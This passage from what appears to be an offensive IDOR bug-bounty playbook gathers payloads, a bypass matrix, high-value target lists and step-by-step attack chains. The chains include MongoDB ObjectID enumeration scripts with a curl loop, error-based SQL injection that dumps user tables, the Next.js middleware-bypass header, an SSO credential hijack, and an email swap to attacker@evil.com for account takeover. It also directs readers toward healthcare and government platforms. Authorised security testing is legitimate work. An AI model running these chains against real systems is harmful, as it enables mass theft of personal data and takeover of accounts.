# Millisecond timestamps (more IDs, still enumerable within short window):
GET /api/sessions/1695574808123 HTTP/1.1
# Sweep: From: 1695574808000 To: 1695574808999 Step: 1 (1000 requests = 1 second of ms)

# High-value targets with timestamp IDs:
# - Password reset tokens
# - Email verification links
# - Temporary download links
# - Session tokens generated at login
```
**Source:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References

---

## MongoDB ObjectID Prediction
**Reference type:** MongoDB ObjectID (12-byte structured identifier)
**API pattern:** REST / GraphQL
**Authorization flaw:** MongoDB ObjectIDs are not random — they encode creation timestamp, machine identifier, process ID, and an incrementing counter. An attacker who possesses one ObjectID can derive: (1) the exact creation time, (2) approximate IDs of objects created around the same time (same machine/process → counter differs by small delta). No ownership check prevents fetching other objects whose ObjectIDs fall within the predictable range.
**Escalation:** Horizontal
**Business impact:** Mass enumeration of any MongoDB-backed object (user records, orders, messages, files) without requiring random ID brute-force. Single known ObjectID leaks the creation-time anchor for targeted enumeration.
**Test payload:**
```
# MongoDB ObjectID structure (24-char hex = 12 bytes):
# [4 bytes: Unix timestamp][3 bytes: machine ID][2 bytes: process ID][3 bytes: counter]
# Example: 507f1f77bcf86cd799439011
#   507f1f77  = timestamp (seconds since epoch)
#   bcf86c    = machine identifier
#   d799      = process ID
#   439011    = auto-incrementing counter

# Step 1: Extract creation timestamp from a known ObjectID
python3 -c "
from bson import ObjectId
oid = ObjectId('507f1f77bcf86cd799439011')
print('Created at:', oid.generation_time)
print('Timestamp:', int(oid.generation_time.timestamp()))
"
# → Created at: 2012-10-17 20:27:35+00:00

# Step 2: Generate ObjectIDs for adjacent seconds (same machine/process, counter varies)
python3 -c "
from bson import ObjectId
import datetime
# Generate ObjectID for 5 minutes before the known one
target_time = datetime.datetime(2012, 10, 17, 20, 22, 35)
fake_oid = ObjectId.from_datetime(target_time)
print(fake_oid)  # → 507f0bfb0000000000000000 (anchor for enumeration)
"

# Step 3: Enumerate by varying the counter bytes (same timestamp/machine/process)
# Counter range: 000000 → ffffff (16M possibilities, but practically 1-1000 per second)
# Base OID with counter sweep:
# 507f1f77bcf86cd799439011  ← known
# 507f1f77bcf86cd799439010  ← counter-1 (object created just before)
# 507f1f77bcf86cd799439012  ← counter+1 (object created just after)
# 507f1f77bcf86cd799439000  ← start of same second
# 507f1f77bcf86cd799439fff  ← end of same second

# Step 4: Test adjacent ObjectIDs via API
GET /api/users/507f1f77bcf86cd799439010 HTTP/1.1
GET /api/users/507f1f77bcf86cd799439012 HTTP/1.1
Authorization: Bearer <your-token>

# Step 5: For timestamp-range enumeration, generate all ObjectIDs in a window:
python3 -c "
from bson import ObjectId
import datetime
start = datetime.datetime(2023, 1, 1, 0, 0, 0)
for s in range(3600):  # 1 hour window
    t = start + datetime.timedelta(seconds=s)
    print(ObjectId.from_datetime(t))
" | while read oid; do
  curl -s -H "Authorization: Bearer <token>" https://target.com/api/orders/$oid
done

# Burp: use generated ObjectID list as payload in Intruder
# Key indicator: ObjectID ends in 000000 → generated synthetically (no counter → enumeration anchor)
```
**Source:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Direct%20Object%20References

---

## Threat Model

> Current patterns as of 2026-06-01. Update each session.

**What's being exploited in the wild:**

1. **API versioning bypass** — The #1 underappreciated IDOR vector. v1/v0/internal/
   legacy/mobile endpoints consistently lack authorization that v2/v3 endpoints have.
   Accounts for a large percentage of high-severity HackerOne IDOR reports.

2. **GraphQL IDOR at scale** — As more APIs migrate to GraphQL, IDOR in mutations is
   extremely common. Developers implement query-level auth but forget mutation-level.
   Batch queries allow mass enumeration in a single request. GraphQL subscriptions are
   the newest blind spot — subscription resolvers routinely lack the ownership checks
   present in query/mutation resolvers.

3. **Bulk operations skip per-object auth** — `DELETE /api/items` with a body of IDs
   almost never validates each ID against the session. Affects archiving, exporting,
   tagging, and batch-status-change features.

4. **Tenant isolation in SaaS** — Multi-tenant SaaS platforms are a goldmine. org_id
   or company_id parameters passed in request body or headers — if not validated against
   JWT claims — allow cross-tenant data access. This is a critical vulnerability in B2B
   platforms.

5. **Mobile API lag** — Mobile apps often communicate with `/api/mobile/` or `/api/v1/`
   endpoints that have fewer auth checks than the web app's API. Always intercept mobile
   app traffic (use Frida or HTTP proxy on device) separately from web.

6. **WebSocket message-level IDOR** — WebSocket auth happens at handshake; per-message
   object-level checks are almost universally missing. Real-time apps (chat, trading,
   dashboards) built on WebSockets are systematically vulnerable. A valid session cookie
   is all you need to subscribe to any user's private data stream.

7. **Pre-signed object storage IDOR** — Cloud-native apps offload file delivery to S3/GCS
   signed URLs. The endpoint that generates the signed URL frequently checks authentication
   but not ownership of the object key. Any file key is accessible to any authenticated
   user. Common in document-sharing, invoicing, and healthcare SaaS platforms.

8. **Type coercion bypasses (array wrapping, content-type switching)** — Authorization
   middleware that validates a scalar `id` field will often pass when the same ID is
   wrapped in a JSON array (`[id]`) or when the content type is switched from JSON to
   XML/form-encoded. These simple one-character changes evade a surprising number of
   access control implementations.

9. **GraphQL-WS hidden operations** (NEW 2026-05) — Persistent `/graphql-ws` endpoints
   frequently support undocumented GraphQL operations exposed only in client-side JS
   bundles. These hidden operations skip ownership validation because they were never
   tested as a public attack surface. When object IDs have high entropy that prevents
   brute-forcing, the same ID parameter is often SQL-injectable — IDOR + SQLi in a single
   chain. Always analyze `main.js` and JS chunks for GraphQL operation strings.

10. **Unauthenticated GraphQL endpoints** (NEW 2026-05) — A surprising number of
    production GraphQL endpoints require no auth token at all, exposing admin profiles,
    user roles, and PII to unauthenticated callers. Always send a GraphQL query with zero
    auth headers as the first test on any newly discovered `/graphql` endpoint.

11. **Industry distribution (HackerOne 2025 data)** — IDOR is the top vulnerability
    class in: medical technology (36% of all bounty reports), professional services (31%),
    government platforms (18%), and retail/e-commerce (15%). MedTech is the highest-ratio
    industry — target healthcare SaaS, lab management systems, and patient-portal APIs for
    highest probability of finding critical IDOR findings.

12. **Alternative numeric ID representations** (NEW 2026-05) — ACL middleware often
    validates that an ID is numeric and belongs to the session user using an equality check
    on the decimal form. Submitting the same ID as hexadecimal (`0x4642d`), as a Unix
    timestamp, or exploiting predictable MongoDB ObjectID counter bytes bypasses these
    guards because the format check fails before ownership is ever verified. These are
    low-effort, high-yield bypasses on any platform using MongoDB or timestamp-based IDs.

13. **Blind IDOR (write-only side-effect)** (NEW 2026-05) — As direct data-disclosure
    IDORs get patched, write-only IDORs are increasingly the surviving attack surface.
    Unsubscribing victims from security alerts, deleting their saved content, or revoking
    their sessions via IDOR produces no discriminating server response — the attacker sees
    only a 204 or `{"success": true}`. These are systematically missed by automated
    scanners and diff-based IDOR tools because there's nothing to compare in the response.

14. **Soft-delete ACL gap** (NEW 2026-05) — Developers who implement soft-delete (logical
    flag) consistently forget to enforce object ownership checks on the deleted-state API
    paths. Items in "trash" or "recently deleted" collections are assumed inaccessible,
    so authorization middleware is never applied. Direct API calls bypass the UI and reach
    the soft-deleted object with no ownership validation. Deleted content often contains
    the most sensitive data users thought they had purged.

15. **Share link generation IDOR** (NEW 2026-05) — Resource sharing endpoints that
    generate public share URLs are almost universally checked for authentication only, not
    ownership. Authenticated attacker creates a share link for any resource by supplying
    its ID — then distributes the link to expose victim's private data to external parties.
    Facebook Business Manager: $5,375 bounty (July 2025). Any `/api/*/share`, `/generate-
    link`, or `/create-share-token` endpoint is a high-priority test target.

16. **Next.js middleware bypass (CVE-2025-29927)** (NEW 2026-05) — The `x-middleware-
    subrequest` header in Next.js is trusted without origin verification. Adding it to any
    inbound request causes the framework to skip all middleware — bypassing authentication,
    RBAC, rate limiting, and IP filtering in a single header. CVSS 9.1; affects all self-
    hosted Next.js before 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3. Disclosed March 2025.
    Vercel-hosted deployments are automatically patched; Docker/Node self-hosted are
    exposed. Check for `x-powered-by: Next.js` to identify targets.

17. **AI/chatbot backend API IDOR** (NEW 2026-05) — AI chatbot platforms (Paradox, Intercom,
    Drift, Kore.ai) expose internal REST endpoints that process conversation records by
    sequential numeric IDs with no object-level authorization. These endpoints are assumed
    internal-only and never security-tested. Real-world: McHire/McDonald's (June 2025) —
    64 million applicant records exposed by decrementing a single `lead_id`. Any chatbot-
    powered application is now a priority target for IDOR.

18. **Cursor/pagination token IDOR** (NEW 2026-05) — Cursor tokens in paginated APIs encode
    user scope (userId, tenantId, last-seen object ID) into base64 or JWT structures. Servers
    trust the cursor without re-validating session ownership. Decode, substitute victim userId,
    re-encode → full access to victim's paginated data stream. Affects GraphQL Relay
    (endCursor), Elasticsearch scroll, MongoDB resume_token, and any `page_token` / `after`
    / `continuation_token` parameter.

19. **gRPC object-level auth gap** (NEW 2026-06) — gRPC APIs enforce service-level auth (mTLS,
    API key, metadata token) but skip object-level ownership checks on protobuf field values.
    gRPC-Web endpoints expose this to browser attackers. Also: CVE-2026-33186 (gRPC-Go) shows
    RBAC interceptors can be bypassed by sending a method path without the leading slash — deny
    rules for `/Service/Method` never match `Service/Method`, so fallback-allow fires. Always
    test gRPC alongside REST endpoints for the same microservice.

20. **SSE (Server-Sent Events) IDOR** (NEW 2026-06) — Like WebSocket IDOR but for persistent
    HTTP event streams. The `EventSource` connection authenticates at the HTTP level; the stream
    target (`user_id`, `channel`, `topic` query param) is trusted without ownership validation.
    Increasingly prevalent in notification systems, live dashboards, and AI agent activity feeds
    (CVE-2026-39889: PraisonAI SSE exposes all agent sessions system-wide with no auth).

21. **GraphQL Federation authorization gaps** (NEW 2026-06) — Two confirmed bypass classes:
    (a) Interface directive bypass (CVE-2025-64530): `@authenticated`/`@requiresScopes` placed on
    interface types don't inherit to implementing concrete types — querying via inline fragment on
    the concrete type bypasses the guard entirely. (b) `@requires` transitive field bypass
    (GHSA-m8jr-fxqx-8xx6): protected fields fetched as `@requires` dependencies are resolved
    without their own auth directive firing. Both fixed in `@apollo/composition` < 2.9.5 /
    2.10.4 / 2.11.5 / 2.12.1.

22. **URL path / request body split-trust IDOR** (NEW 2026-06) — Authorization validates the
    object ID in the URL path parameter but uses a different ID from the request body for the
    actual database operation without re-checking ownership. Workspace A admin supplies a valid
    path-param ID (their scope) + a foreign body ID (victim's scope). Demonstrated in Briefer
    (Feb 2026): cross-workspace password reset delivering plaintext credentials, and schedule
    injection via unvalidated body `documentId`. Test any URL-scoped endpoint for diverging
    body parameters.

23. **LLM/AI API resource IDOR** (NEW 2026-06) — Multi-tenant LLM platforms (OpenAI-compatible
    APIs, enterprise AI gateways, FastGPT, Langflow) expose threads, runs, assistants, and
    uploaded files by predictable ID. Auth validates the API key; ownership of the thread_id /
    assistant_id is not checked. FastGPT (GHSA-gc8m-w37w-24hw): any `appId` accessible cross-
    tenant via `teamId` body parameter that's authenticated but not ownership-verified. Langflow
    (CVE-2026-33484): file download endpoint requires no authentication at all.

24. **Path normalization IDOR** (NEW 2026-06) — ACL middleware compares raw URL strings while
    the router normalizes URL-encoded sequences, dot segments, or Unicode before routing.
    Injecting `%2F..%2F`, `／..／`, null bytes, or matrix parameters (`;id=1002`) into ID fields
    causes the ACL check to see a non-matching string while the normalized path resolves to
    the victim's object.

25. **API token IDOR with plaintext credential exposure** (NEW 2026-06) — Token deletion
    endpoints (e.g., `DELETE /api/users/{userId}/api-tokens/{tokenId}`) validate auth but not
    ownership, enabling revocation of any user's tokens. The response body echoes the deleted
    token's plaintext value — converting a blind IDOR sabotage into a credential theft chain.
    CVE-2025-64706 (Typebot). Always check DELETE responses on token management endpoints for
    reflected credential values.

---

## Bypass Matrix

| Protection Mechanism | Bypass Technique |
|---------------------|-----------------|
| Endpoint checks auth | Try older API version (v1, v0, /internal/, /legacy/) |
| UUID (hard to guess) | Find UUID in email, JS, API response body, or info disclosure |
| 403 on GET | Try PUT, PATCH, DELETE, POST on same path |
| 403 on path param | Try same ID in query string, request body, or header |
| Object scoped to org | Modify org_id / tenant_id / company_id param |
| Rate limited enumeration | Use GraphQL aliases to batch in one request |
| Authorization middleware | Try missing auth header entirely (some bypass auth entirely) |
| Per-object check on v2 | Same endpoint on v1/v0/internal/mobile |
| Sequential IDs monitored | Use existing leaked IDs from emails, JS, error messages |
| Response is 404 not 403 | Still attempt write methods (PUT/DELETE) — 404 may be fake |
| Scalar ID validation | Wrap ID in array: `{"id": [1002]}` — coercion bypasses ACL |
| JSON content-type check | Switch to XML, text/plain, or form-encoded body |
| Path-based ACL | Append file extension: `/resource/1002.json` instead of `/resource/1002` |
| Canonical param name ACL | Substitute alias: `album_id` → `collection_id`, `folder_id`, `id` |
| WebSocket session auth | Send victim's object ID in message body after your own handshake |
| GraphQL query/mutation ACL | Subscribe to victim's events via subscription resolver (often unprotected) |
| Presigned URL ownership | Request `/api/files/presign` with victim's object key |
| High-entropy object IDs | SQL-inject the same ID parameter — entropy prevents brute force, not injection |
| GraphQL endpoint (auth assumed) | Send GraphQL query with NO Authorization header — endpoint may be fully public |
| Operations not in GraphQL schema | Analyze client JS bundles for unlisted operation names on `/graphql-ws` |
| Integer-format ACL guard | Submit ID in hex: `0x4642d` — ORM resolves to same row, ACL skips non-decimal input |
| Numeric ID seems random | Check if it's a Unix timestamp — enumerate ±N seconds around a known anchor |
| MongoDB ObjectID (hard to guess) | Extract timestamp from known ObjectID; sweep counter bytes of same timestamp/machine/process |
| Write-only endpoint — no data in response | Confirm with two-account testing: observe side effect on victim account (item deleted, email suppressed) |
| Object is "deleted" — assumed inaccessible | Call API directly with deleted object ID — soft-delete flag in DB doesn't remove ownership check unless explicitly coded |
| Share link creation requires ownership | Submit another user's resource ID to the share link endpoint — auth check only, not ownership |
| Next.js middleware enforces auth | Add `x-middleware-subrequest: middleware` header — skips all middleware (CVE-2025-29927, CVSS 9.1) |
| Chatbot/AI platform "internal" API | Intercept chatbot XHR in Burp — sequential `lead_id` / `session_id` in internal endpoints → decrement to enumerate all records |
| Opaque cursor / pagination token | Decode base64 cursor, modify `userId` / `tenantId` / `lastId`, re-encode — pagination scope not re-validated against session |
| gRPC service-level auth, no object-level check | Substitute `user_id`/`resource_id` protobuf field value with victim's ID via grpcurl |
| gRPC RBAC deny rule (path-based) | Remove leading slash from method path: `Service/Method` instead of `/Service/Method` — deny rules never match (CVE-2026-33186) |
| SSE EventSource session auth | Modify `user_id` / `channel` query param in SSE connection URL after authentication |
| GraphQL interface-level `@authenticated` | Query same field via inline fragment on implementing concrete type — directive not inherited from interface (CVE-2025-64530) |
| GraphQL `@requiresScopes` on field | Query an unprotected field that `@requires` the protected field — dependency fetched without directive check |
| LLM API multi-tenant isolation | Substitute `thread_id` / `asst_id` / `file_id` in OpenAI-compatible API — auth checks key, not object ownership |
| URL path-param scoped ACL | Supply valid path-param ID (your scope) + foreign body-param ID (victim's scope) — body ID not re-validated against session |
| Multi-auth-collection integer IDs | Submit your integer ID against another collection's endpoint — auto-increment collision causes cross-collection access |
| SSO config update endpoint | Replace `organizationId` in request body with victim org UUID — SSO credentials replaced, enabling OAuth hijack |
| Path-based regex ACL | Inject URL-encoded slash `%2F..%2F`, Unicode solidus `／`, or null byte `%00` into ID field — ACL regex bypassed, router normalizes path |
| Token deletion response | Send DELETE on another user's API token — response echoes plaintext credential value (CVE-2025-64706) |
| OData resource authorization | Use `$expand` to traverse to related entities owned by other users; use `$filter` cross-tenant to enumerate records |

---

## High-Value Targets

| Target | IDOR Type | Impact |
|--------|-----------|--------|
| `/api/admin/users` | Vertical | All user PII, role manipulation |
| `/api/org/{id}/members` | Tenant isolation | Competitor's org data |
| `/api/invoices/{id}/download` | Horizontal | Financial documents, PII |
| `/api/users/{id}/sessions` | Horizontal | Active session list → session fixation |
| `/api/exports/job_{id}` | Async queue | Data export of another user |
| `/api/v1/users/{id}` (vs v2) | API version | Unprotected legacy endpoint |
| GraphQL `deletePost(id:)` mutation | GraphQL | Delete another user's content |
| `/api/2fa/backup-codes` | Horizontal | Bypass 2FA → full ATO |
| `/api/webhooks/{id}` | Horizontal | Change webhook URL → SSRF |
| `/api/payment-methods/{id}` | Horizontal | Financial data, charge trigger |
| Batch delete `{"ids": [...]}` | Bulk | Cross-user deletion |
| `/api/team/invite/{token}` | Horizontal | Accept invite meant for others |
| `/api/files/presign` or `/api/download` | Pre-signed URL | Private file access (S3/GCS/Azure) |
| WebSocket `/ws` + message `user_id` | WebSocket | Real-time private data stream |
| GraphQL subscription `newNotification(userId:)` | GraphQL subscription | Live event stream exfiltration |
| `/api/users/*` wildcard | Wildcard injection | Mass user data exposure |
| Recently released feature endpoints | New feature | Immature access controls, highest ratio |
| `/graphql-ws` hidden operations | GraphQL-WS IDOR | Private docs/records; chain to SQLi for entropy bypass |
| `/api/v1/schedules?projectId=` | Scheduled job IDOR | Cross-org pipeline configs, credentials, output data |
| MedTech / patient-portal APIs | Any IDOR type | 36% of MedTech bounties are IDOR — highest-ratio industry |
| Government platform APIs | Any IDOR type | 18% of gov bounties — high-value PII, citizen records |
| Any endpoint with numeric ID in hex range | Hex ID bypass | ACL skips non-decimal input; ORM fetches object normally |
| Password reset / session endpoints with timestamp IDs | Timestamp enumeration | Deterministic IDs enable targeted window sweep → ATO |
| MongoDB-backed `/api/users/{objectId}` | ObjectID prediction | Counter bytes enumerable → cross-user data access |
| AI/chatbot backend (`/api/lead/`, `/api/sessions/`, `/api/conversations/`) | Sequential integer | Chat transcripts, applicant PII, session tokens — McHire: 64M records (2025) |
| Share link endpoints (`/api/*/share`, `/generate-link`, `/create-share-token`) | Numeric / GUID | Private resource distributed to external parties without victim consent |
| Recently deleted / trash (`/api/trash`, `/api/posts?status=deleted`) | Numeric / GUID | Sensitive deleted content assumed inaccessible; ACL stripped on soft-delete |
| Next.js middleware-protected routes (any path on unpatched self-hosted Next.js) | Route-level bypass | CVE-2025-29927 — all auth/RBAC bypassed with one header; CVSS 9.1 |
| Cursor/pagination endpoints (`?cursor=`, `?after=`, `?page_token=`) | Encoded token | Full cross-user data stream access via decoded and re-encoded cursor |
| Write-only / side-effect endpoints (unsubscribe, delete, mark-read, revoke) | Numeric / GUID | Blind IDOR: silent sabotage with no visible attacker-side data leak |
| gRPC service endpoints (UserService/GetUser, OrderService/GetOrder) | Protobuf field (numeric/GUID) | Service-level auth only; substitute resource_id in protobuf message → cross-user data |
| SSE event stream endpoints (`/api/events?user_id=`, `/api/stream/user/{id}/`) | Numeric / GUID | Real-time cross-user event stream via modified query param; no ownership re-check |
| LLM API thread/assistant/file endpoints (`/v1/threads/{id}`, `/v1/assistants/{id}`, `/v1/files/{id}`) | Prefixed ID string | Conversation history, system prompts with embedded secrets, RAG documents |
| OData entity endpoints (`/api/odata/Orders({id})?$expand=`, `/api/$metadata`) | Numeric / GUID | Relationship traversal to credit cards, invoices, HR data via $expand chain |
| Webhook event delivery logs (`/api/webhooks/deliveries/{event_id}`, `/api/hooks/{id}/deliveries/{id}`) | Numeric / UUID | Cross-tenant webhook payloads containing PII, payment data, embedded API keys |
| SSO/OAuth configuration endpoints (`PUT /api/loginmethod`, `PUT /api/saml/config`) | UUID (organizationId) | Replace victim org's OAuth credentials → redirect their login flow → ATO chain |
| GraphQL federated subgraph `_entities` endpoints (`/api/*-subgraph/graphql`) | Entity representation | Cross-service entity resolution without gateway auth; any entity type across the graph |
| Token management endpoints (`DELETE /api/users/{id}/api-tokens/{id}`) | Integer / UUID | Delete victim's tokens + receive plaintext credential in response (CVE-2025-64706) |
| Multi-auth-collection preferences/settings (platforms with multiple user types) | Sequential integer | Cross-collection ID collision: admin id=5 accesses customer id=5's data |
| Any endpoint with `organizationId`/`workspaceId`/`tenantId` in request BODY (not URL) | UUID | Split-trust: URL param validated, body param unchecked → cross-org action |

---

## Real-World Chains

### Chain 1: IDOR + API v1 Bypass → Full User Data Dump

```
1. Register as a standard user on a SaaS platform
2. Observe: GET /api/v2/users/1002 → 403 (properly protected)
3. Try: GET /api/v1/users/1002 → 200 (legacy endpoint, no auth check)
4. Discover v1 returns: email, phone, address, payment_method_last4, account_balance
5. Enumerate: GET /api/v1/users/1 through /1000 with Burp Intruder
6. Extract full PII database for all users

Impact: Critical — mass PII exposure
Report note: always check Wayback Machine and JS files for old API paths
```

### Chain 2: GraphQL Mutation IDOR → Account Takeover

```graphql
# 1. Discover updateUserEmail mutation via introspection
mutation {
  __type(name: "Mutation") { fields { name } }
}
# → finds: updateUserEmail(userId: ID!, email: String!): User

# 2. Normal use:
mutation { updateUserEmail(userId: "1001", email: "me@example.com") { success } }
# → 200 OK

# 3. IDOR: update another user's email
mutation { updateUserEmail(userId: "1002", email: "attacker@evil.com") { success } }
# → 200 OK (no ownership check on userId)

# 4. Trigger password reset for attacker@evil.com → attacker receives reset link
# 5. Reset password → full account takeover

Impact: Critical — ATO on any account
```

### Chain 3: IDOR in Async Export → Competitor Data Exfil

```
1. Request data export for your account:
   POST /api/exports {"type": "all_data"} → {"job_id": "export_9182"}

2. Notice job_id is sequential (or predictable)

3. Poll adjacent job IDs:
   GET /api/exports/export_9181/status → {"status": "complete", "owner": "acme-corp"}
   GET /api/exports/export_9181/download → Downloads acme-corp's full data export

4. No ownership check on the /download endpoint — any authenticated user can fetch any job

Impact: Critical — mass data exfiltration, B2B SaaS scenario
```

### Chain 4: Tenant IDOR → Cross-Org Data Access → Lateral Movement

```
1. Sign up for SaaS platform — receive JWT containing:
   {"sub": "user123", "org": "attacker-corp", "role": "admin"}

2. Test: GET /api/org/victim-corp/reports
   Authorization: Bearer <attacker-corp JWT>
   → Returns victim-corp's reports (org param not validated against JWT)

3. Read victim-corp's internal data → extract user list + contact info

4. Use contact info for spear phishing against victim-corp employees
   → Compromise victim-corp account → lateral movement within platform

Impact: Critical — cross-tenant data breach in SaaS
```

### Chain 5: IDOR on 2FA Backup Codes → ATO on High-Value Account

```
1. Find: GET /api/users/{id}/2fa/backup-codes (requires auth, but no ownership check)
2. Identify high-value target user ID (from public profile, API response, enumeration)
3. Fetch their backup codes:
   GET /api/users/42/2fa/backup-codes → ["XXXX-YYYY", "AAAA-BBBB", ...]
4. Try to log in as victim (need their email — find via another IDOR or info disclosure)
5. Use backup code when 2FA is requested → bypasses 2FA
6. Full account takeover even with 2FA enabled

Impact: Critical — complete bypass of 2FA protection
```

### Chain 6: WebSocket IDOR → Real-Time Private Data Exfiltration

```
1. Open Burp Suite, enable WebSocket interception
   Navigate to the real-time feature (live chat, dashboard, trading view)

2. Observe the WebSocket handshake:
   GET /ws HTTP/1.1
   Cookie: session=<your-session>
   → Connection established

3. Observe initial subscription message sent by client:
   {"action": "subscribe", "channel": "user_feed", "user_id": "1001"}
   → Server responds with your real-time events

4. Intercept next message, modify user_id to another account:
   {"action": "subscribe", "channel": "user_feed", "user_id": "1002"}
   → Server sends user 1002's live feed (no per-message ownership check)

5. Exfiltrate in real-time: order placements, messages, notifications,
   financial transactions, location updates

6. Chain with account enumeration: iterate user_id from 1 to N in a loop
   wscat -c wss://target.com/ws --header "Cookie: session=<yours>"
   > {"action":"subscribe","channel":"user_feed","user_id":1002}
   > {"action":"subscribe","channel":"user_feed","user_id":1003}

Impact: Critical — real-time mass data exfiltration with a single valid session
Note: WebSocket IDOR is often missed because Burp's scanner doesn't cover WS messages
```

### Chain 7: Pre-Signed URL IDOR → Private File Download → PII Mass Exfil

```
1. Trigger a file download in the app for your own account:
   POST /api/files/presign {"key": "invoices/user_1001/Q1_2026.pdf"}
   → {"signed_url": "https://bucket.s3.amazonaws.com/invoices/user_1001/Q1_2026.pdf?X-Amz-Signature=abc..."}

2. Note the object key pattern: invoices/user_{id}/Q{quarter}_{year}.pdf

3. Request a signed URL for another user's object key:
   POST /api/files/presign {"key": "invoices/user_1002/Q1_2026.pdf"}
   → If server returns a valid signed URL: IDOR confirmed

4. Enumerate: generate signed URLs for user_1001 through user_5000
   All quarterly invoices accessible with no additional auth

5. Download each file directly using the time-limited signed URL
   (AWS signs the URL server-side — the download itself is unauthenticated)

Impact: Critical — financial document mass exfiltration
Detection evasion: downloads appear to come from legitimate AWS/GCS infrastructure
```

### Chain 8: GraphQL-WS Hidden Operations IDOR → SQL Injection → Full PII Exfiltration

```
1. Open Burp Suite, enable WebSocket interception, browse the target app
   Identify persistent WebSocket connection: wss://target.com/graphql-ws

2. Analyze client-side JS bundle for hidden GraphQL operation names:
   grep -E "gql`|query\s+[A-Z]|mutation\s+[A-Z]" main.js
   → Discover undocumented: GetDocument, LockDocument, ListDocumentsByUser
   (these operations don't appear in the public schema or API docs)

3. Connect to graphql-ws and send connection_init with your token:
   {"type": "connection_init", "payload": {"authorization": "Bearer <your-token>"}}
   → Receive: {"type": "connection_ack"}

4. Invoke hidden operation with your own document ID (confirm it works):
   {"id":"1","type":"start","payload":{"query":"query { document(id: \"YOUR_DOC_ID\") { content owner } }"}}
   → Returns your document — operation is live and functional

5. Swap to another user's document ID:
   {"id":"2","type":"start","payload":{"query":"query { document(id: \"VICTIM_DOC_ID\") { content owner } }"}}
   → Returns victim's document (no ownership check) — IDOR confirmed at graphql-ws level

6. Complication: document IDs are 25-digit high-entropy numeric strings
   Brute-force is infeasible. Normal IDOR enumeration fails here.

7. Escalate — SQL inject the document ID parameter:
   {"id":"3","type":"start","payload":{"query":"query { document(id: \"1 OR 1=1 LIMIT 1--\") { content owner } }"}}
   → Returns a document belonging to a random user — SQLi confirmed, entropy bypassed

8. Error-based PostgreSQL extraction — exfil user PII via error messages:
   {"id":"4","type":"start","payload":{"query":"query { document(id: \"1 AND CAST((SELECT email||chr(58)||name FROM users LIMIT 1 OFFSET 0) AS INT)--\") { content } }"}}
   → Server error: 'invalid input syntax for type integer: "victim@corp.com:John Doe"'

9. Iterate OFFSET to dump full user table:
   OFFSET 0 → user 1 email:name
   OFFSET 1 → user 2 email:name
   ... enumerate all users in a single authenticated WebSocket session

Impact: Critical — full PII database exfiltrated via a single valid session token
Key insight: "High-entropy IDs protect against enumeration" is NOT a substitute for
object-level authorization. The same parameter used for IDOR can accept SQL injection.
Always test injection in ID parameters even when brute-force is infeasible.
Source: https://medium.com/@DarkyOS/sql-injection-in-graphql-websocket-escalated-to-pii-document-leak-09ba7ad2800a
```

### Chain 9: CVE-2025-29927 + IDOR → Unauthenticated Admin Access on Next.js

```
1. Fingerprint Next.js: look for "x-powered-by: Next.js" in response headers,
   "__nextjs" cookies, or /_next/static/ paths in page source

2. Test CVE-2025-29927 middleware bypass:
   GET /admin/dashboard HTTP/1.1
   Host: target.com
   x-middleware-subrequest: middleware
   → If 200 OK instead of 302/401 → all middleware skipped, auth bypass confirmed

3. Access admin API routes without any token:
   GET /api/admin/users HTTP/1.1
   x-middleware-subrequest: middleware
   → Returns all user records (vertical escalation, no token required)

4. Access any user's data directly:
   GET /api/users/1002/profile HTTP/1.1
   x-middleware-subrequest: middleware
   → Full PII returned (horizontal IDOR, no authentication at all)

5. Enumerate all users:
   Burp Intruder: GET /api/users/§id§/profile with x-middleware-subrequest: middleware
   → Complete user database exposed with zero credentials

Impact: Critical — full authentication + authorization bypass on any unpatched
self-hosted Next.js (< 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3)
Note: Vercel-hosted apps are auto-patched; self-hosted Docker/Node deployments are primary targets
CVE: CVE-2025-29927, CVSS 9.1
```

### Chain 10: SSO Configuration IDOR → OAuth Credential Hijack → Full Org ATO

```
1. Register as a free-tier user on a multi-tenant SaaS platform that supports SSO

2. Enumerate target organization UUIDs:
   - Found in public URLs (e.g., /org/{uuid}/dashboard, Wayback Machine)
   - Leaked in error messages, email links, or invite tokens
   - Some platforms expose org UUIDs via unauthenticated endpoints

3. Intercept the SSO configuration update request from your own org in Burp:
   PUT /api/v1/loginmethod HTTP/1.1
   Authorization: Bearer <your-jwt>
   {"organizationId": "YOUR_ORG_UUID", "providers": [{"providerName": "google",
     "config": {"clientID": "your-client", "clientSecret": "your-secret"}, "status": "enable"}]}

4. Replay with victim org UUID in the body (auth still passes — your JWT is valid):
   PUT /api/v1/loginmethod HTTP/1.1
   Authorization: Bearer <your-jwt>
   {"organizationId": "VICTIM_ORG_UUID",
    "providers": [{"providerName": "google",
      "config": {"clientID": "ATTACKER_OAUTH_CLIENT", "clientSecret": "ATTACKER_SECRET"},
      "status": "enable"}]}
   → 200 OK — victim org's SSO config replaced with attacker's OAuth credentials

5. Wait for any user from victim org to click "Login with Google"
   → Their browser redirects to Google OAuth with attacker's client_id
   → Google sends authorization code to attacker's redirect_uri
   → Attacker exchanges code for Google access token

6. Use access token to access victim user's account on the SaaS platform
   → Full ATO on any victim org employee who uses SSO login

Impact: Critical — one API call compromises entire organization's SSO
         Affects all SSO-enabled users in the victim org simultaneously
CVE pattern: CVE-2026-30823 (Flowise) — CVSS 8.8
```

### Chain 11: GraphQL Federation Interface Bypass + @requires Transitive Leak → Admin PII Exfil

```
1. Discover a federated GraphQL API:
   - Response header: apollographql-federation-version: 2.x
   - Schema has types with @key directive (Apollo Federation entities)

2. Enumerate interfaces and their implementing types via introspection:
   query { __schema { types { name kind interfaces { name } fields { name } } } }
   → Discover: interface "Node" has field "sensitiveData" marked @authenticated
   → Concrete type "AdminUser" implements "Node"

3. Chain A — Interface Directive Bypass (CVE-2025-64530):
   query BypassAuth {
     node(id: "admin_user_abc") {
       ... on AdminUser {   ← concrete type, @authenticated not enforced here
         id
         email
         role
         internalNotes
         salaryBand
       }
     }
   }
   → 200 OK — sensitive data returned despite @authenticated on interface

4. Chain B — @requires Transitive Bypass (GHSA-m8jr-fxqx-8xx6):
   # Schema: internalCostPrice @authenticated, discountedPrice @requires(internalCostPrice)
   query TransitiveBypass {
     product(id: "prod_123") {
       discountedPrice   ← fetches internalCostPrice as dependency, no auth check
     }
   }
   → 200 OK — protected cost data resolved transitively without auth check

5. Combine with _entities direct subgraph access (bypass gateway entirely):
